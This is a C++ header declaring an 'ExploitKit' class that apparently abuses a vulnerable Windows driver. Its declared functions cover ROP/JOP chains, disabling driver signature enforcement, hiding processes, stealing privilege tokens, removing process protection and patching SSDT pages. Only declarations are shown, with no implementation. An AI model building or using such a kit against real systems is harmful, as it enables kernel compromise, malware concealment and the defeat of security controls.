#pragma once
#include "global.h"
#include "offsets.h"
//leetcoded a bit so its time for oob
class VulnerableDriver; 

class Kit {
public:
	kerneloffsets offsets;
	VulnerableDriver& driver;
	Kit(VulnerableDriver& drv) : driver(drv), offsets{ 0 } {}

	bool initoffset(char option); 

	bool InitBase() { //======= initilization 
		return initoffset('?'); //by passing down a dumb character we skip the init for rop or dse. 
	}
	bool InitRop() {
		return initoffset('r'); // r for rop
	}
	bool InitDSE() {
		return initoffset('d'); //d for dse inititization
	}


	 //everything required for a rop chain (rop.cpp)
	UINT64 tidfinder(DWORD tid);
	UINT64 stackbasefinder(UINT64 ethread);
	UINT64 targetretaddress(UINT64 stackbase, UINT64 ntobase);
	void setuprop();
	void ropreturn(UINT64 ntobase, UINT64 targetret, UINT64 threadhandle);


	//everything relating to eprocess structure (eprocess.cpp)
	UINT64 admineprocess();
	UINT64 getprocessbypid(UINT64 pid);
	void hideprocessbypid(UINT64 pid);
	void tokenupgrader(UINT64 pid);
	void tokenupgradebyaddr(UINT64 addr);
	void unhidebyaddr(UINT64 addr);
	UINT64 getkrnlbase(const char* targetName);
	void removeppl(UINT64 pid);

	//everything related to remapping SSDT tables (remap.cpp)
	void FreezeProcess(UINT64 pid);
	void UnfreezeProcess(UINT64 pid);
	UINT64 getpteaddr(UINT64 virtualAddress, UINT64 pteBase);
	UINT64 getbase();
	NTSTATUS ExecuteKernelFunction(UINT64 arg1, UINT64 arg2, UINT64 arg3, UINT64 arg4, UINT64 target_function_rva);
	void CloneSSDTPage(UINT64 original_page_va, void* shadow_page);
	void PatchShadowSSDT(UINT64 ntobase, UINT64 kesdtbase, UINT64 entry_virtual_address, UINT64 original_page_va, void* shadow_page, UINT64 target_function_rva, UINT32 sysno);
	void SwapPTE(UINT64 original_pte_addr, UINT64 shadow_pte_addr, UINT64& orig_pte_val);

	//everything related to jop chain (jop.cpp)
	UINT64 deviceObjectFromHandle(HANDLE hDevice);
	void startjop(UINT64 targetEProcess, UINT64 nvBase, UINT64 ntosBase, UINT64 deviceObject, UINT64 ioctlSlotAddr, HANDLE hDevice);
	void setupjop(UINT64 targetEProcess);

};
extern Kit* ExploitKit;